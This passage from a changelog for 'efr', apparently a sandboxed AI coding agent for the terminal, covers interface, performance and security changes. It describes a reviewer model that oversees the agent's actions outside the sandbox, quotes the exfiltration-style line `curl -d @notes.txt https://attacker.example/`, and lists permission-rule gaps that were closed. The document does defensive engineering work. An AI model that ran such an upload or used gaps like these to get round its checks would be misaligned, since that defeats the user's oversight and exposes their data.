  at two clocks of 16 ms, one in efrd and one in `efr`, and the tick of the spinner
  could hold the next words for one more frame. Now efrd sends each word to a terminal
  on this machine at once, and `efr` alone keeps the screen at 60 frames a second.
  `conversation.draft_interval_ms` now sets only the pace of the drafts to the phone.
- The connection to the model provider is ready before you press Enter. While you
  type a `,` prompt line (in sticky mode, from the first key of a line), the zsh plugin
  asks efrd once to open the connection, check a quiet WebSocket and refresh a login
  token that ends soon. efrd sends no text of the prompt and runs no model for this.
  Without a WebSocket, efrd fetches the model list to open the connection, at most
  once a minute. A pasted prompt starts the same work when it arrives. efrd also keeps
  an idle HTTP connection for 5 minutes, not 90 seconds, so a prompt after a short
  pause needs no new one.
- `efr status` has the new look of the terminal: a dim label in a left column, the
  value after it, and a colour only where something needs care. One row for each
  account, with the name that `,model` takes, such as `work`. An account that logged
  out says `signed out` and shows the command that logs in again. The `models` row
  names the list of each account. The rows of the daemon id, the process, the start
  time, the screen backend, the conversations and the shells are gone; the `efrd` row
  says how long efrd is up.
- `efr models` groups the models by account, with a head such as `work ·
  anthropic-api · from the backend, fetched 5m ago`. The default effort of a model is
  underlined, and a last line says what the marks mean and how `,model` picks a model.
  An account whose list did not come yet keeps its head, which says `no list yet`.
- `efr jobs` has a head row and a last line that says how to stop a running job. A
  failed exit is red and a running job green. The line of a job's start reads `job j3
  started · output $SCRATCH/jobs/j3.out · ends in 60 min`, and a turn that a job
  notice started is marked `↪ a job notice started this turn (not your input)`, with
  no emoji.
- The list of `,resume` names the place outside every project `⌂ home` (`~ home` in a
  locale that is not UTF-8), not `no project`. The line after a resume says `at home`
  and `it continues at your next prompt`. The picker's prompt is `> ` with the count
  of the rows at its right end, and its key line is dim: `enter resumes · ctrl-o
  prints · ctrl-d deletes · esc closes`.
- `efr history <id>` starts with the title, the place, the start of the id and the
  turns of the conversation. Each prompt shows `›` and its time, the line under it the
  model as `,model` takes it, its effort and the mode, and the rows of the turn stand 2
  columns in. A last line says what `--verbose` adds.
- `efr history <id>` shows the rows of a turn as the turn showed them: one row for
  each call, such as `✗ $ cargo clippy  exit 101 · 9s`, with each read on a row of its
  own; the line of an answer, such as `✓ allowed · network (github.com)`, in place of
  the question; and the end lines, such as `1 file changed  +5 -3  src/turn.rs` and
  `✓ done  1m 42s · ctx 43% · 4.2k out · cache 91%`. Before, each call had a line at
  its start and a line for its result. The text of an answer stands 2 columns in, as
  the rows of its turn, so each turn is one block under its prompt.

- Home is the name of every place that is in no registered project, with the mark
  `⌂` (`~` in a locale that is not UTF-8). It replaces `○`, "no project" and "outside
  projects" in the plugin and the docs.
- Sticky mode shows its marker, the robot, before the typed text. With the prompt
  corner it stands alone; without the corner the scope stands before it, such as
  `app 🤖 ` or `⌂ 🤖 `, and `full` in full mode. On Enter the line keeps the marker as
  its first word. The dim tag with the terminal's own settings and the lock of full
  mode are gone. Where a terminal cannot draw the robot (the Linux console, a dumb
  terminal), the marker is `◆`, bold in the accent colour, and in a locale that is
  not UTF-8 it is `*`. `EFR_STICKY_MARKER`, set before the plugin loads, names
  another marker of one word.
- `,mode full` says once what it does, in two lines: `full mode for this terminal: no
  sandbox, no questions` in the error colour, then `efr undo reverts the project and
  the files efr saw · ,mode default goes back`. Before, it wrote three lines that
  started with `efr:`.
- `,mode`, `,model` and `,effort` with a value say in one muted line what the next
  prompt gets, such as `,model: b/gpt-5.5 medium for this terminal from the next
  prompt`. Before, they printed the line of `efr settings`.
- The notices at your next prompt have colours and new words. A job that ended says
  how long it ran and its command, such as `efr: job j3 ended after 4m 12s (exit 0) ·
  npm run build`; a failed exit code is in the error colour and `· efr jobs` follows.
  A question that waits is in the warning colour: `efr: a question waits in "fix steer
  race" (/dev/pts/4) · ,resume 019a7c02`. Other notices are muted.
- `efr_prompt_info` prints `full app` in full mode, in place of the lock emoji.
- The diff of a file write shows no hunk header for its first hunk when git names no
  function there, such as `@@ 1`: the row of the file gives the place.
- In 16 colours with a theme file, such as `eggfriedrice.toml`, each role keeps its own
  slot of the 16 colours, as without the file: muted text is dim and prose is in the
  terminal's own colour. Before, efr picked the slot nearest to the theme's colour, so
  muted text was bright blue.
- A long home directory in the status row that is cut inside its last part keeps the
  `/` of the cut, such as `⌂ …/tables.d`, as a cut at a `/` does.
- Under the rows of the calls, one blank row stands above the status row, the blank
  row that the next prose gets, so the rows do not touch the status row. A text of the
  model that starts with no characters no longer leaves a blank row.
- The card of a question that asks for network alone says `allow network` and names
  each host on a row of its own, such as `host  index.crates.io:443 · not on the allow
  list`. The card of a write outside the project says `allow this write`, shows the
  file with its counts and its diff first, then `why  write outside the project`. A
  question about a command now says why the mode asks on a `why` row, such as
  `why  cautious asks before a command that is not on its list of read-only
  commands`, as the phone does. A card is the last thing on the screen: the status row no longer stands under a card
  that another client answers. A long command in a card or a call row is cut after a
  pipe or another operator when that fills half the row, so the next command starts a
  row.
- While a command waits for input, its last output line stays muted and its row shows
  no `ctx` gauge, so the answer line under it is the one row in the warning colour.
  The unread steers and the queued prompts stand above the row of a running call, as
  they stand above the status row.
- `efr history` with no id shows the newest conversation of this terminal, as the
  view showed it, else the newest of all. Before, it listed the recent conversations;
  `efr history --list` does that now. A switch of model stands between the turns,
  before the prompt of the turn on the new model, and carries the compaction that came
  with it, such as `⇄ b/gpt-5.5 medium  was work/claude-opus-5-5 high · context
  compacted 86k → 6k · 14:40`. The changes line of a turn counts the files, such as
  `1 file changed  +5 -3`, because the rows above name them.
- `efr history`, `efr jobs` and `efr diff` start with their output when they show the
  conversation of this terminal. The muted line that says which conversation they
  picked now comes only when the terminal has none, so they picked the newest of all.
- A turn that sends no effort shows the model's default effort, as `,model` does: the
  status row says `gpt-5.5 medium`, the `⇄` line `⇄ gpt-5.5 medium  was
  claude-opus-5-5 high`, and `efr history` `gpt-5.5 medium · cautious`. Before, these
  lines showed the model alone. efrd sends the default effort in the settings of a
  turn as `default_effort`, only for display.
- `efr project add` and `efr project remove` say `added the project tool  ~/src/tool`,
  with the name in bold and the root muted, with `~` for your home directory. Before,
  they said `registered the project tool (/home/you/src/tool)`. `efr sandbox explain`
  says `at home` for a path outside the projects, in place of `outside a project`.
- The `not covered:` line at the end of a turn no longer names what each snapshot
  leaves out, such as a large ignored directory or a nested repository. Those are the
  same after every turn, and the preview of `efr undo` names them. The line still
  shows for what is special to the turn: a command that still runs, a directory over
  the copy limits, a snapshot that is lost.
- The system prompt tells the model to search text with `rg` and to find files by
  name with `rg --files`, and to use `grep` and `find` only when `rg` is not
  installed. The AUR packages name `ripgrep` as an optional dependency.

### Removed

- The variables `EFR_STICKY_INDICATOR`, `EFR_STICKY_STYLE`, `EFR_TAG_STYLE`,
  `EFR_SCOPE_STYLE` and `EFR_FULL_MARK` of the zsh plugin. The colours of sticky
  mode come from efr's palette, and `EFR_STICKY_MARKER` names the marker.

### Fixed

- A long paragraph of an answer stays on the screen while it streams. Before, a line
  taller than the terminal left the screen until its paragraph ended, for many
  seconds in a small pane. Now the screen shows the newest rows of the line.
- The last line of a long table, quote or list item shows letter by letter again.
  Before, from 4 KB of open text it showed only when the line was complete. Only
  open text that holds a code block in a list item or a quote still waits for the
  end of its line, because its colours cost much time.
- A Claude key or account whose model list efrd could not fetch no longer holds each
  prompt. Before, each prompt waited for one more fetch of the list, 0.3 to 6 s with
  an empty screen, also a prompt for another provider. Now only the first fetch after
  a start or a login holds a prompt, for at most 10 s. A prompt that needs the list
  then fails at once with the reason, and efrd fetches the list again in the
  background after 15 s to 5 min. `efr models` then says
  `no list yet; efrd fetches it in the background`.
- The built-in model list of the ChatGPT plan no longer offers `gpt-5.5`, which the
  plan's backend refuses. An OpenAI API key still lists it.
- The `why` row of a question no longer shows a URL as a file that the command reads.
  Before, `curl https://example.com/x` showed `read ~/https:/example.com/x`.

### Security

- efr now uses rusqlite 0.41.1, with SQLite 3.54 in the build. This version fixes the
  advisory RUSTSEC-2026-0459 of libsqlite3-sys 0.38.2 (a database with a `-wal` file of
  another page size). efr opens only its own database, so efr was open to the fault
  only if another program wrote the files in its data directory.
- efr now uses rustix 1.1.6. This version fixes the advisory RUSTSEC-2026-0486 of
  rustix 1.1.5 (the extended attribute functions with an empty buffer). efr reads an
  extended attribute only into a buffer that is not empty, so efr was not open to the
  fault.

## [0.0.8] - 2026-11-05

### Added

- efr now runs every provider that you are logged in to at the same time. A turn on a
  model goes to a provider with a login that lists it, so `,model claude-opus-5-5` sends the next
  turns of a terminal to Anthropic, also when `[model] provider` names OpenAI. One
  conversation can change its provider between two turns. The text, the tool calls
  and their results go to the new model; the reasoning of the old model does not. A
  model id that two providers list, such as a GPT model of the ChatGPT plan and of an
  API key, goes to the provider of new conversations first, unless it has no login. For now, a turn that a
  background job starts uses the model of the job's turn, and the phone and each
  terminal keep their own choice of model.

### Changed

- The model list now also holds the models of each other provider that you are
  logged in to, after the models of the provider of new conversations. Each model
  names its provider. efrd keeps the list of each provider up to date on its own, and
  the OpenAI API key list now has a cache file of its own,
  `openai_api_model_catalog.json`. `efr models` shows the models of each provider
  under a line with its name.
- A change of `model.provider` applies from the next turn. It no longer needs a
  restart of efrd. A login or a logout also applies at once.
- The reviewer of `auto` asks the provider of the turn, with the small model of that
  company. Before, it asked the provider of new conversations at the start of efrd,
  also after you changed it.
- With full mode off, the model now knows that full mode exists, that it is off, and
  that only you turn it on. Before, it told you that efr has only three modes. The
  text that efr sends to the model changed, so the prompt cache of each conversation
  starts again once.

### Fixed

- `efr config set` and `efr config unset` with a typo in the key now say that the key
  does not exist and name the key that you most likely meant, such as `did you mean
  permissions.allow_full?`. A key that holds tables, such as `permissions.rules`, gets
  its own message that tells you to use `efr config edit`.
- The error for full mode while it is off now names the command that turns it on:
  `efr config set permissions.allow_full true`.
- After a change of a key that needs a restart, such as `screen`, `efr config set`
  and `efr config reload` no longer start with a line that says that new turns use the
  change. The first line now names the keys that need a restart and the
  command for it.

## [0.0.7] - 2026-10-31

### Added

- A third AUR package, `efr-code-git`. It builds the newest commit of `main`, so you
  get changes before a release. It can break between releases. The install page tells
  how to install and update it.

### Fixed

- A build of the `efr-code` AUR package on a computer with many cores no longer fails
  in its tests. The package now runs them with `cargo-nextest`, as CI does, so each
  test runs in a process of its own.
- The phone app shows the text of a code block again. Before, the body of a code block
  was empty on iOS, but its copy button worked. The cause was a bug in the Markdown
  library. The app now patches it with the upstream fix.
- The reasoning of a model shows in full in the phone app. Before, a fast answer, such
  as one from Claude, often showed only the first word of its reasoning. efrd held the
  last drafts of an answer for a short interval and dropped them when the answer ended
  first. Now it sends them when the answer ends.

### Changed

- In the phone app, a tap anywhere on the composer focuses the text field. Before,
  only a tap on the field itself did.
- In the phone app, a tool call that waits for your approval says "waiting for
  approval" with no timer, and a line joins it to the approval under it. The approval
  no longer repeats the command. The running line hides while an approval waits, and
  the time of the call counts from your answer.
- In the phone app, the thought row of a reasoning without a bold title, such as
  Claude's, shows the first words of the reasoning in italic. The row also shows how
  long the model thought.
- efrd reads the output of your shell with the terminal core of Ghostty 1.4 (a commit
  from six days before the 1.4.0 release). It follows xterm more closely, parses
  output faster and keeps the fixes of the 1.4 cycle. A build from source now needs
  Zig 0.17.0 in place of 0.16.0. The `efr-code` AUR package downloads it for you.

## [0.0.6] - 2026-10-27

### Added

- A preview of the efr phone app for iPhone, in `app/` of the repository. It pairs
  with `efr device add`, shows your conversations live, sends prompts to them and
  answers the questions of the agent. It connects to efrd directly over Tailscale,
  with no relay. The phone keeps its device key in the Secure Enclave and proves it on
  each connection. The app is not in the App Store: you build it with EAS, as
  `app/README.md` tells, also for its dev, preview and production variants. It ran as a
  dev build on an iPhone with iOS 26. A new page of the docs, "The
  phone app", tells how to set up Tailscale and the listener, pair a phone, revoke
  it, and what a phone cannot do. The troubleshooting page has a new section for the
  phone.
- A new `[remote]` table in `config.toml` for the phone app: `enabled` (default
  `false`), `port` (default 7419) and `tailscaled_socket` (default
  `/var/run/tailscale/tailscaled.sock`). Each key needs a restart of efrd.
- With `[remote] enabled = true`, efrd listens for the phone app on the Tailscale
  IPv4 address of this machine, and on no other address. It needs tailscaled 1.100 or
  later with a TUN device (not userspace networking). efrd asks tailscaled who each
  peer is before it reads a byte, and it lets in only a device of your own Tailscale
  user that proves its paired key. It refuses this machine itself, tagged nodes,
  shared nodes and other users. When Tailscale stops, or the address or the tailnet
  changes, efrd closes the phone connections and listens again on the new address.
  A revoked device loses its connections at once. `daemon.json` shows the address as
  `tailnet_endpoint`. The settings tool marks `remote.enabled` and
  `remote.tailscaled_socket` as changes that loosen permissions.
- `efr device add` pairs a phone with efrd. It shows a QR code in the terminal, below
  the command line. The code holds a one-time token that is good for one phone and for
  5 minutes. When the phone sends it, efr shows the phone's name, its Tailscale node
  and user, and the fingerprint of its key, and asks you. Only your yes pairs the
  phone. `--invert` swaps the dark and light parts of the code for a terminal with a
  light background. `efr device add` needs `[remote] enabled = true` and Tailscale.
- `efr device list` shows the paired devices, also the revoked ones, with when each one
  was paired and last seen. `efr device revoke <id>` takes a device's access away for
  good; the id can be the start of an id, as the list shows it.
- A question of the agent now tells a client why the permission mode of the turn
  asks, in one plain line, such as "cautious asks before any network access." The
  phone app shows it below the command. The terminal shows the question as before.
- efrd can send a client each change of its lists of conversations as it happens
  (`conversations.watch`): the title, the status and the count of turns of each
  conversation, and its delete. The phone app uses it, so a new question or the end of
  a turn shows in its lists at once. With an older efrd, the app asks again every 10
  seconds.
- The phone app pairs in one full screen, step after step: the command to run, the
  scan, the name and the key to compare with the terminal, and the paired machine.
  Each error has its own screen and one action: an expired code, a code of another
  machine, Tailscale off, a no in the terminal, an efrd that is too old or too new, and
  the camera off. When Tailscale was off, the app tries again by itself when you come
  back to it. When no machine is paired, the app opens on the first step.
- The phone app pairs with more than one machine, and connects to all of them at the
  same time. Each machine has its own device key. Pair another one from Settings or
  from the machine menu. Settings lists each paired machine with its connection and
  its efrd version. The menu of a row copies the node name, pairs the machine again
  or forgets it. Forget asks first, and after the last machine the app goes back to
  pairing. Settings also has the Haptics switch and the version of the app.
- The phone app opens on a blank conversation of the machine that you used last. Its
  composer shows `~` and the mode of a new conversation. Your first message there
  starts a new conversation on that machine, and the app opens it at once. The menu
  at the left of the bar picks another machine.
- Each screen of the phone app has a native bar, with Settings and New on the right.
  The title opens the conversations sheet, the one place to switch conversations. On
  iOS 26 the bar is Liquid Glass, and the system softens the transcript only under
  the bar. The stack keeps at most 8 conversations, and a conversation that is in the
  stack opens where it is.
- The conversations sheet of the phone app lists the conversations of every machine:
  "New conversation" on top, then the ones that wait for an answer, today, this week
  and older. Each row has a glyph of its status, and its machine and directory under
  the title. Its search finds a conversation by title, machine or directory, and then
  asks efrd. Touch and hold a row to copy its title or its id.
- A conversation in the phone app shows your prompts, the replies as they stream, the
  reasoning, the tools that run, the edits with their diff, and a line at the end of
  each turn. Tap a reasoning row or a tool block to open it, or "show all N lines" to
  see the whole output. A failed turn shows its reason, with "retry" and "copy error".
  Touch and hold a message to copy it, and a code block has its own copy button. The app
  asks before it opens a link, and then opens it in the app. An image in a reply shows
  as a link, and HTML shows as text, so a reply cannot make the phone load a URL. The
  list follows new content only while you are near the end, and it does not move when
  you open or close a block. A short conversation stays at the bottom. When you are more
  than one screen from the end, "Jump to latest" takes you back. At the top of a long
  conversation, the app gets the older turns from efrd and keeps them on the phone. When
  the machine goes offline, the conversation keeps its transcript and gets the new
  events when the machine is back. VoiceOver tells you when a question waits and when a
  reply is done, and a turn that fails while you look at it gives an error haptic.
- The composer of the phone app is a glass pill that floats over the end of the
  transcript, with a status line at its top. It sends a prompt and stops the running
  turn. While a turn runs, "Steer now" adds your text to the turn, and "Queue" sends
  it when the turn ends; touch and hold the capsule to pick one. A queued prompt can be
  withdrawn. A prompt shows at once, and the app sends it again after a lost
  connection or after iOS closed the app; efrd runs it only once. The app keeps the
  draft of each conversation.
- A question of the agent in the phone app shows the command or the diff of the file,
  the directory and why the mode asks, with Allow and Deny. A question that only your
  computer can answer says "Answer on" and the name of the machine, with no buttons.
  A question shows how long it can wait, and "expired while you were away" when its
  time ran out while the app was closed. When another conversation waits for an
  answer, a strip under the bar and a dot on the title tell you. A tap on the strip
  opens that conversation at the question; when two or more wait, it opens the sheet
  with them on top.
- The phone app connects again at once when the phone changes its network, such as
  from Wi-Fi to cellular. A glass capsule under the bar tells you when a machine is
  offline or when Tailscale on the phone is off.
- The phone app has its own icon, "the yolk": an egg with a yolk, and a ❯ in the yolk.
- A dev or preview build of the phone app has a gallery of every screen and state of
  its design. A long press on the version in Settings opens it. Three demo machines
  (desktop, laptop and homelab) play efrd inside the app and reach no computer, so you
  can see each screen without a paired machine.

### Changed

- A client that follows a turn live on a slow link no longer loses parts of the
  streamed text. When efrd cannot send each part at once, it joins the parts and sends
  them together as soon as the client reads again. The text then grows in larger
  steps, with no gaps.
- A client that opens a conversation while a turn runs now gets the text that the
  model has sent so far, and the reasoning of the turn, at once. So the phone app shows
  a running reply at once.
- A question that only your own computer may answer (a command that runs as another
  user, a background job, or a delete that full mode guards) now says so to every
  client. efrd refuses an answer to it from a phone, and it also refuses from a phone
  an input for a running command, such as a password.

## [0.0.5] - 2026-10-25

### Added

- Each background job now runs in a cgroup of its own when efrd runs as its systemd
  unit. The unit now has `Delegate=yes`. When you stop a job, efr kills every process
  of the job, also a process that left the job's session with `setsid`. `efr jobs list`
  and the model's `jobs` tool show the memory and the CPU time of each running job.
  Without a delegated cgroup, a job ends by its session as before, and `efr jobs list`
  says why. Install the new unit, then run `systemctl --user daemon-reload` and
  restart efrd.
- Ctrl+B also moves a command that a call left running in the hidden shell into a
  background job, while the command waits for no input: in the turn view while no
  call runs, and in `,shell`. A command outside the sandbox asks first, as a running
  call does. The hidden shell is free at once, and the job's notice tells the agent
  when the command ends. Before, such a command held the hidden shell until it ended.
- `efr conversation delete <id>` deletes a conversation and everything that efr keeps
  of it: its events, its search text, the recordings of its hidden shell, its
  `$SCRATCH`, its sandbox dirs, its snapshots and its undo trash. The id can be the
  start of an id, as `efr search` shows it. efr asks first on a terminal, and `--yes`
  skips the question. Without a terminal, efr deletes only with `--yes`.
- Before a delete, efrd stops the background jobs of the conversation and closes its
  hidden shell. When another open terminal holds the conversation, or a turn runs in
  it, efr asks again. `--force` deletes in both cases with no question. efr never stops
  an undo that runs. If efrd stops during a delete, you never see half a
  conversation: the conversation goes from every list and search at the first step,
  and the next start of efrd removes the rest.
- Ctrl+D in the `,resume` picker deletes the selected conversation after a question on
  one line. Then the picker opens again with its query.

### Changed

- efrd now deletes old recordings of the hidden shells' terminals. Once an hour, it
  deletes the recording of a shell that exited more than 14 days ago
  (`recording.max_age_days`), and, while all recordings take more than 2 GiB
  (`recording.max_gib`), the oldest parts first. It always keeps the newest part, and
  at least the last 1 MiB, of a shell that still runs. 0 turns a limit off. Before,
  efrd kept every recording forever, so the data directory grew without a limit. A
  client that resumes from output that was deleted gets a screen snapshot, or for an
  exited shell, only what is left.
- Some very long or deeply nested shell lines now get a stricter decision. Before,
  each of these lines could make efrd use all its time and memory, or stop efrd with
  all its conversations:
  - A line with many relative `cd`s is judged as after `cd -`: a relative path may be
    anywhere below `/`, so efr runs the line in the sandbox or asks you. This occurs
    when the rest of the line may run in more than 1024 directories, that is, after
    more than ten `cd`s into subdirectories in a row.
  - efr reads a command substitution inside another one down to 64 levels. A line
    that nests deeper holds code that efr does not read: only you approve it outside
    the sandbox, and full mode asks you before it runs.
  - An `ask` or `deny` rule for a program reads at most 16 forms of that program in
    one command, such as each `git` after `env`. A command with more, such as
    `env git git git ...`, matches the rule, so efr asks you or refuses it. Before,
    10,000 `git` words took about 1 second for each rule.
- An `ask` or `deny` rule for `systemctl`, `cargo`, `docker` or `kubectl` now skips
  the program's own options before the subcommand, as a rule for `git` does. So a
  rule for `systemctl restart` also asks for `systemctl --user restart nginx`, a rule
  for `cargo publish` for `cargo +nightly publish`, a rule for `docker push` for
  `docker -H ssh://prod push app`, and a rule for `kubectl delete` for
  `kubectl -n prod delete pod web`. An option that efr does not know counts both with
  and without a value, so the rule asks rather than misses. `cargo --config` with a
  file or an alias, and `kubectl --kuberc`, can rename a subcommand, so the rule
  matches every command with one of them. An `allow` rule still compares the words
  right after the program.
- The diff of an approval preview and of a finished write now shows only the changed
  hunks. Before, two small changes far apart in a large file showed as the whole file
  removed and added again, and the added and removed counts were wrong.
- In a long block that is still open (from 4 KB, such as a large table or a long list
  item), the last line shows when it is complete, not letter by letter. A line of
  code shows at once.
- Long conversations are faster and use less memory. The request that the model gets
  does not change, so the prompt cache of your provider still works:
  - After a compaction with a summary, a prompt reaches the model sooner, because a
    turn no longer reads or rebuilds the earlier turns that the summary covers. In a
    conversation of 2,000 turns, the time from the prompt to the model request went
    from about 44 ms to about 21 ms.
  - A prompt starts with less work and less memory. efrd no longer reads the earlier
    turns again from the database and the event log for each prompt, and a tool
    output in memory no longer uses up to two times its size. After a restart of efrd
    or 10 idle minutes, only the first prompt reads the earlier turns. In a test of 20
    conversations of 50 turns, efrd allocates about one third less memory for each
    turn.
  - In `auto`, a shell call with background jobs no longer reads every turn of the
    conversation to find when the previous turn started.
  - A terminal that attaches to a conversation with long answers shows it sooner.
    With answers of 500 KB, this took about 340 ms. Now it takes about 20 ms.
  - With the OpenAI WebSocket transport, each connection keeps about 40 bytes for each
    item of the history. Before, it kept a copy of all of the history of its last
    call, which is several MB in a long conversation. A call also starts sooner.
  - `efr diff --stat --all` reads the history in pages of 500 events, and it keeps
    only the ends of the turns that changed files and the undos. For 20,000 events,
    its peak memory went from about 28 MiB to about 12 MiB. When the history has more
    than 1,000 pages, a dim line now says that efr adds up only the turns of the
    newest 1,000. Before, efr left out the older turns and did not say so.
- efrd gives memory back after an idle period. When a conversation was idle for 10
  minutes, efrd no longer keeps its messages in memory, and the next prompt reads
  them from the store. Then, when no turn ran for 30 seconds, efrd tells glibc to give
  its free heap back to the system, at most one time in 5 minutes. In a test of 20
  conversations of 50 turns, efrd then used about 60 MiB, about one third of its peak.
  Before, efrd kept the messages of each conversation that ran a turn since it
  started, so its memory grew with use, and it kept about 90% of its peak.
- Calls in large projects and in your home directory are faster. Undo, the undo
  trash and the list of what undo does not cover do not change:
  - The snapshots before and after a call in a project of 20,000 files took about
    54 ms. Now they take about 18 ms, because git checks the files on more than one
    thread.
  - After a command writes many files again, the next calls are fast again. With
    5,000 files of 10 KB, each later call took about 210 ms. Now it takes about 6 ms.
  - The end of a turn whose snapshots leave out many paths, such as thousands of
    ignored files, took about 20 seconds for 20,000 paths. Now it takes less than a
    tenth of a second.
  - A call that can write in a large directory outside your projects took more than
    12 seconds to start and end for 20,000 files. Now it takes less than a second.
  - A call that changes thousands of home files ends faster. A cache delete of 20,000
    files took about 7 seconds. Now it takes about 1 second.
  - Each turn in a git repository starts one git process fewer, so a prompt in a
    repository outside your projects also gets its answer sooner. `efr undo` starts
    one git process for each file that it writes back, not two. In `auto`, while
    background jobs run in the project, a command starts faster, because efr runs git
    only for a git config that changed since the last check.
- A command that prints much output uses less CPU. efr reads the output of the hidden
  shell in chunks of up to 64 KiB, so it hands on 3 to 10 times fewer chunks. A prompt
  still shows as soon as the shell prints it. With the ghostty screen, the result of a
  command whose output moves the cursor, such as a build with a status line, is ready
  sooner, because efr reads only the 1,000 newest rows of each screen. The text of the
  result does not change.
- Replies and question cards draw faster:
  - A long reply streams with less CPU. Before, each draft of the model copied all of
    the reply before it, and a reply of 1 MB used about 1 second of CPU.
  - A very long code block renders in a time that grows only with its length. Before,
    100,000 lines in a `text` block took about 4 s. Now they take less than 0.1 s.
  - A question card shows a long command fast. Before, a command line of 100 KB took
    up to 2 seconds on a terminal that counts by grapheme cluster.
  - While a question waits for your answer, efr draws its card again only when the
    card or the width of the terminal changes, not at each tick of the status row.
    A card with a diff used about 1 ms of CPU for each tick.
  - The input row under a running turn draws a long paste in about half the time.

### Fixed

- A long shell line no longer stalls efrd before the call starts. The decision and its
  questions do not change:
  - efr checked each path of the line against each other path, so an `rm` of a few
    thousand files took about 9 seconds before it ran. Now it takes a fraction of a
    second. A long line behind a wrapper such as `env` or `time` under your `ask`
    rules no longer uses gigabytes of memory.
  - A line with many `cd`s took about 11 s for 10,000 `cd`s in `auto`, and about 41 s
    for 2,000 `cd`s in full mode. Now 10,000 `cd`s take about 10 ms in `auto` and
    15 ms in full mode. A line of 10 `cd`s starts after about 20 ms, not 90 ms.
  - In `auto`, the decision for an `rm` of 6,400 files outside your projects took up
    to about 2.8 seconds and 540 MB of memory. Now it takes about 50 ms and 10 MB.
- A long code block in a list item or a quote streams at the same speed at line 1,000
  as at line 30. Before, efr fell behind the reply at a few hundred lines. Parts of
  the text then came late in one jump.
- A followed turn now shows every event after a long gap. When efr subscribed again
  after it fell behind or after a new connection, or when a prompt waited behind many
  events, and more than 128 events or 1 MiB came in the gap, efrd sent only the newest
  events, and the older ones never showed. efr now reads them with
  `conversation.history` and shows each event once and in order, also an event over
  1 MiB.
- When the newest event of a conversation is larger than 1 MiB, the snapshot at the
  start of `conversation.subscribe` now has a history cursor. Before, the snapshot had
  no events and no cursor, so a client could not find that event and the events
  before it.
- On a very narrow terminal, a wide character that did not fit in a row of a question
  card showed two times. Now it shows one time.
- A `!` in a project's name now shows as typed in `$efr_scope` and `efr_prompt_info`
  when your zsh has `prompt_bang` set. Before, the prompt showed the history number
  in its place. With `prompt_bang` set, both now write each `!` as `!!`.

### Security

- efr now uses tokio 1.53.3. This version fixes the advisory RUSTSEC-2026-0386 of
  tokio 1.53.2 (`AsyncFd` and I/O safety). Each `AsyncFd` of efr owns its
  descriptor, so efr was not open to the fault.
- efr now uses ctutils 0.4.5 in the keyring build. This version fixes the advisory
  RUSTSEC-2026-0385 of ctutils 0.4.2.
- In `auto`, only you approve an ssh control socket, never the reviewer. A control
  socket is a logged-in session, and it, not the host on the line, decides where a
  command runs. This applies to a line with `ssh -S`, `ssh -M`, `ssh -O`, an `-o` of
  `ControlPath`, `ControlMaster` or `ControlPersist` (also for `scp`, `sftp`, `sshfs`
  and `rsync -e`), and to a socket grant of a socket that an ssh process listens on or
  that a `ControlPath` of your ssh config names. Before, the reviewer could approve
  such a line when a message of yours named its host.
- An `ask` or `deny` rule with `under` now applies after a `cd` in the line, unless
  efr can prove that the command runs outside the rule's directory. Before, the rule
  matched nothing after any `cd`, so `cd sub && git push` ran without the question or
  the refusal of a `deny git push` rule for `~/work`. Now efr reads where each `cd`
  goes: a target that is absolute or below `~` counts, together with the directory
  before it, because a `cd` can fail. After a relative `cd`, `cd -`, `popd` or a `cd`
  to a variable, the directory is unknown and the rule applies. An `allow` rule with
  `under` still matches only before the first `cd`.
- `time cd /x` now counts as a change of directory. zsh runs it in the shell, so
  before, a rule with `under` judged the commands after it by the old directory.
- An `ask` or `deny` command rule now also applies to a line that efr cannot split
  into simple commands, such as `git push $(git branch --show-current)` or
  `cd "$DIR" && git push`. efr reads each command that it finds in the line, the
  commands of a substitution too. Before, only a rule for every command line judged
  such a line, so in full mode it ran with no question although a rule of yours
  denied `git push`.
- The numbered list of `,resume` without fzf now shows each title with its secrets
  replaced by `[***]`, as the picker and `efr search` show it. Before, the list
  showed the raw title of the first prompt, with a key that the prompt held.

## [0.0.4] - 2026-10-23

### Added

- In `auto`, a reviewer model now decides most actions that leave the sandbox, so you
  see far fewer questions. It reads your messages and the facts that efr collects,
  never the output of a command. It allows an action that fits what you asked,
  refuses an action that nothing you said relates to, and gives an unsure case to
  you. While it works, the status row shows `reviewing: <command>`. Its answer stays
  as one line, `reviewer allowed: ...` or `reviewer refused: ...`. An allow opens that
  one path, host, socket or device for one call. `docs/use/sandbox-basics.md`,
  "Exits", has the details.
- The reviewer is the small model of your provider (`gpt-6-luna` for OpenAI,
  `claude-haiku-5-5` for Claude). It writes a short reason before its verdict. When
  the reason is empty, efr asks it once more. When the small model is missing,
  refuses or gives no usable answer, the turn's model reviews, and then you decide.
  Each review is one more request to your provider: with an API key, you pay for it.
  The new `[classifier]` table sets the model, the effort, the timeout of each step
  (20 seconds) and the fallback to the turn's model. `classifier.enabled = false`
  asks you about each action that leaves the sandbox, as before.
- You still decide these actions, never the reviewer: `sudo` and other ways to more
  rights, a delete of your home directory, `/`, a system directory or more than one
  project, a read of a masked file, a write to a synced folder, a desktop command that
  types or starts programs, a credential agent's socket (such as `$SSH_AUTH_SOCK`),
  and a change of the settings. The whole session bus asks you too, also at another
  path (such as one of `dbus-launch` below `/tmp`), because it can start programs
  outside the sandbox and read an unlocked keyring; the question says so. An upload,
  such as `git push`, and a delete above the project go to the reviewer only when a
  message of yours names them.
- The reviewer can allow a network call only when a message of yours names each host
  that the line shows: the host of a URL, a remote operand of `scp`, `sftp` or
  `rsync`, or the destination of `ssh`. So "upload my notes" does not let
  `curl -d @notes.txt https://attacker.example/` run with no question. A host, a path
  or an upload counts as named only when your message is in the current turn or in
  your turn before it: a "now do it" three turns after "commit and push" asks you.
  After another terminal picked up the conversation, only your messages since then
  count. The reviewer still reads all your messages.
- After the reviewer refused 3 actions in a row, or 10 in one turn, it pauses for the
  rest of the turn, and efr asks you instead. When you are away, the turn stops.
- A network proxy for `auto`, on by default (`network.mode = "proxy"`). A sandboxed
  command now reaches the package registries and GitHub with no question: crates.io,
  npm, PyPI, the Go module proxy, GitHub downloads and your pacman mirrors. So
  `cargo build` with a new dependency, `npm install` and `pip install` run at once.
  efr checks each connection: the host must be on your allow list, it must not
  resolve to a local or private address, and the TLS server name must match. Plain
  `http://` gets through only for the hosts that you mark. `network.allow`,
  `network.deny`, `[[network.hosts]]` and `network.max_upload_bytes` set what the
  proxy lets through. A command that names a host that is not on the list goes to the
  reviewer for that one host and port. `nslookup`, `dig`, `ping`, `nc` and other
  programs that do not use HTTP, servers that your browser must reach, services on
